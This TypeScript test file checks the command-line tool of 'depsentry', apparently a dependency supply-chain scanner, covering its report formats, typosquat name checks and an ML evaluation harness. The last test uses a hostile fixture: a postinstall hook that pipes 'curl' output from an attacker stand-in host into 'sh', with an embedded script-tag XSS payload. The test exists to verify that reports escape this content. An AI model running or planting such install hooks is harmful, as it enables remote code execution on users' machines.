import * as assert from "node:assert/strict";
import { spawnSync } from "node:child_process";
import { mkdtempSync, readFileSync, rmSync } from "node:fs";
import { tmpdir } from "node:os";
import { join, resolve } from "node:path";
import { describe, it } from "node:test";
import { generateDemoWorkspace } from "../src/demo.ts";

const CLI_PATH = resolve("src/cli.ts");

function runCli(args: string[]): { status: number | null; stdout: string; stderr: string } {
  return spawnSync("node", [CLI_PATH, ...args], { encoding: "utf8" });
}

describe("depsentry CLI end-to-end", () => {
  it("runs demo subcommand and emits valid JSON report", () => {
    const res = runCli(["demo", "--format", "json"]);
    assert.equal(res.status, 0, res.stderr);
    const parsed = JSON.parse(res.stdout) as {
      summary: { manifestsScanned: number; overallRiskScore: number };
      findings: Array<{ ruleId: string }>;
    };
    assert.equal(parsed.summary.manifestsScanned, 4);
    assert.ok(parsed.summary.overallRiskScore > 50);
    assert.ok(parsed.findings.length >= 6);
  });

  it("exports valid SARIF 2.1.0, CycloneDX 1.5 SBOM, and HTML reports", () => {
    const dir = mkdtempSync(join(tmpdir(), "depsentry-e2e-"));
    try {
      generateDemoWorkspace(dir);

      const sarifOut = join(dir, "report.sarif");
      const sarifRes = runCli(["scan", dir, "--format", "sarif", "--output", sarifOut]);
      assert.equal(sarifRes.status, 0, sarifRes.stderr);
      const sarif = JSON.parse(readFileSync(sarifOut, "utf8")) as {
        version: string;
        runs: Array<{ tool: { driver: { name: string } }; results: unknown[] }>;
      };
      assert.equal(sarif.version, "2.1.0");
      assert.equal(sarif.runs[0]?.tool.driver.name, "depsentry");
      assert.ok((sarif.runs[0]?.results.length ?? 0) > 0);

      const sbomRes = runCli(["sbom", dir]);
      assert.equal(sbomRes.status, 0, sbomRes.stderr);
      const sbom = JSON.parse(sbomRes.stdout) as {
        bomFormat: string;
        specVersion: string;
        components: Array<{ purl: string }>;
      };
      assert.equal(sbom.bomFormat, "CycloneDX");
      assert.equal(sbom.specVersion, "1.5");
      assert.ok(sbom.components.some((c) => c.purl.startsWith("pkg:npm/")));
      assert.ok(sbom.components.some((c) => c.purl.startsWith("pkg:pypi/")));

      const htmlRes = runCli(["scan", dir, "--format", "html"]);
      assert.equal(htmlRes.status, 0, htmlRes.stderr);
      assert.match(htmlRes.stdout, /<!doctype html>/i);
      assert.match(htmlRes.stdout, /depsentry Supply-Chain Security Report/);

      // --fail-on critical exits with code 1 on vulnerable workspace
      const failRes = runCli(["scan", dir, "--fail-on", "critical", "--no-color"]);
      assert.equal(failRes.status, 1);
    } finally {
      rmSync(dir, { recursive: true, force: true });
    }
  });

  it("supports check-name for quick pre-install typosquat screening", () => {
    const bad = runCli(["check-name", "pypi", "reqeusts"]);
    assert.equal(bad.status, 1);
    assert.match(bad.stdout, /WARNING.*requests/);

    const good = runCli(["check-name", "pypi", "requests"]);
    assert.equal(good.status, 0);
    assert.match(good.stdout, /^OK:/);
  });

  it("runs offline ML evaluation harness via eval subcommand", () => {
    const res = runCli(["eval", "--json"]);
    assert.equal(res.status, 0, res.stderr);
    const metrics = JSON.parse(res.stdout) as { f1: number; rocAuc: number };
    assert.ok(metrics.f1 >= 0.9);
    assert.ok(metrics.rocAuc >= 0.95);
  });

  it("escapes HTML special characters, single quotes, and strips control chars in reports", async () => {
    const { formatHtmlReport, formatSarifReport } = await import("../src/reporters/index.ts");
    const { parsePackageJson } = await import("../src/parsers/index.ts");
    const { scanManifests } = await import("../src/scanner.ts");

    const hostile = parsePackageJson(
      JSON.stringify({
        name: "xss-test",
        scripts: {
          postinstall: "curl http://evil.invalid/'><script>alert(1)</script>\x07 | sh",
        },
      }),
      "package.json"
    );

    const report = scanManifests([hostile], ".");
    const html = formatHtmlReport(report);
    assert.ok(!html.includes("<script>alert(1)</script>"));
    assert.ok(html.includes("&#39;"));
    assert.ok(!html.includes("\x07"));

    const sarif = formatSarifReport(report);
    assert.ok(!sarif.includes("\u0007"));
  });
});
